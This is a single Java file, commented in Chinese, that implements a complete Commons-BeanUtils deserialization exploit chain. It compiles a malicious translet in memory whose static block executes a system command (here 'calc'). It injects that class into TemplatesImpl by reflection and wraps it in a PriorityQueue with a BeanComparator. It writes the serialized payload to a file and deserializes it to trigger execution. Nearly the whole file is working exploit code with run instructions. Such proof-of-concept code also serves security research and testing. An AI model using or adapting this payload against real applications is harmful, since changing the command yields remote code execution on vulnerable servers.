package org.example;

import org.apache.commons.beanutils.BeanComparator;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import javax.tools.*;
import java.io.*;
import java.lang.reflect.Field;
import java.net.URI;
import java.util.Arrays;
import java.util.PriorityQueue;

/**
 * CB 链完整利用 —— 单文件，动态编译恶意类，无需任何额外依赖。
 * 运行：java -cp .:commons-beanutils-1.9.4.jar:commons-logging-1.2.jar:$JAVA_HOME/lib/tools.jar CBExploit
 * Windows 将 : 改为 ;
 */
public class CB {

    public static void main(String[] args) throws Exception {
        // 1. 动态编译恶意类，得到字节码
        byte[] evilBytes = compileEvilClass();

        // 2. 构造 TemplatesImpl
        TemplatesImpl tmpl = new TemplatesImpl();
        setField(tmpl, "_bytecodes", new byte[][]{ evilBytes });
        setField(tmpl, "_name", "pwn");
        setField(tmpl, "_tfactory", new TransformerFactoryImpl());

        // 3. 构造 BeanComparator (初始 property = null)
        BeanComparator comparator = new BeanComparator();

        // 4. 构造 PriorityQueue，先放入无害元素
        PriorityQueue<Object> queue = new PriorityQueue<>(2, comparator);
        queue.add("aaa");
        queue.add("bbb");

        // 5. 通过反射修改 property 为 "outputProperties"
        setField(comparator, "property", "outputProperties");
        // 同时把 comparator 内部的比较器换成 JDK 自带的，避免反序列化时找不到类
        setField(comparator, "comparator", String.CASE_INSENSITIVE_ORDER);

        // 6. 替换 PriorityQueue 内部数组为两个 TemplatesImpl 对象
        Object[] queueArray = (Object[]) getField(queue, "queue");
        queueArray[0] = tmpl;
        queueArray[1] = tmpl;

        // 7. 序列化到文件
        String serFile = "D:/environment/products/java/CB1/src/calc.ser";
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(serFile));
        oos.writeObject(queue);
        oos.close();
        System.out.println("[+] 序列化 payload 已写入：" + serFile);

        // 8. 反序列化，触发命令执行
        System.out.println("[*] 即将反序列化，若成功将弹出计算器...");
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(serFile));
        ois.readObject();
        ois.close();
    }

    /** 使用 JDK 内置编译器动态编译 EvilCalc 类，返回字节码 */
    static byte[] compileEvilClass() throws Exception {
        // 恶意类源代码：继承 AbstractTranslet，static 块执行 calc
        String sourceCode =
                "import com.sun.org.apache.xalan.internal.xsltc.DOM;\n" +
                        "import com.sun.org.apache.xalan.internal.xsltc.TransletException;\n" +
                        "import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;\n" +
                        "import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;\n" +
                        "import com.sun.org.apache.xml.internal.serializer.SerializationHandler;\n" +
                        "public class EvilCalc extends AbstractTranslet {\n" +
                        "    static {\n" +
                        "        try {\n" +
                        "            Runtime.getRuntime().exec(\"calc\");\n" +
                        "        } catch (Exception e) {\n" +
                        "            e.printStackTrace();\n" +
                        "        }\n" +
                        "    }\n" +
                        "    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {}\n" +
                        "    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {}\n" +
                        "}\n";

        // 内存中编译
        JavaCompiler compiler = ToolProvider.getSystemJavaCompiler();
        if (compiler == null) {
            throw new IllegalStateException("未找到 JavaCompiler，请确保使用 JDK 运行，且 tools.jar 在 classpath 中");
        }
        DiagnosticCollector<JavaFileObject> diagnostics = new DiagnosticCollector<>();
        StandardJavaFileManager fileManager = compiler.getStandardFileManager(diagnostics, null, null);

        // 自定义源文件对象
        JavaFileObject sourceFile = new JavaSourceFromString("EvilCalc", sourceCode);

        // 编译参数
        Iterable<String> options = Arrays.asList("-d", System.getProperty("java.io.tmpdir"));
        JavaCompiler.CompilationTask task = compiler.getTask(null, fileManager, diagnostics, options, null, Arrays.asList(sourceFile));

        if (!task.call()) {
            for (Diagnostic<?> d : diagnostics.getDiagnostics()) {
                System.err.println(d);
            }
            throw new Exception("编译失败");
        }

        // 读取编译好的 .class 文件
        File classFile = new File(System.getProperty("java.io.tmpdir"), "EvilCalc.class");
        byte[] bytes = java.nio.file.Files.readAllBytes(classFile.toPath());
        classFile.delete(); // 清理
        return bytes;
    }

    // 工具：反射设置字段
    static void setField(Object obj, String field, Object value) throws Exception {
        Field f = getFieldRecursive(obj.getClass(), field);
        f.setAccessible(true);
        f.set(obj, value);
    }

    static Object getField(Object obj, String field) throws Exception {
        Field f = getFieldRecursive(obj.getClass(), field);
        f.setAccessible(true);
        return f.get(obj);
    }

    static Field getFieldRecursive(Class<?> clazz, String name) throws NoSuchFieldException {
        try {
            return clazz.getDeclaredField(name);
        } catch (NoSuchFieldException e) {
            if (clazz.getSuperclass() != null) {
                return getFieldRecursive(clazz.getSuperclass(), name);
            }
            throw e;
        }
    }

    // 辅助类：将字符串当作源文件
    static class JavaSourceFromString extends SimpleJavaFileObject {
        final String code;
        JavaSourceFromString(String name, String code) {
            super(URI.create("string:///" + name.replace('.', '/') + Kind.SOURCE.extension), Kind.SOURCE);
            this.code = code;
        }
        @Override
        public CharSequence getCharContent(boolean ignoreEncodingErrors) {
            return code;
        }
    }
}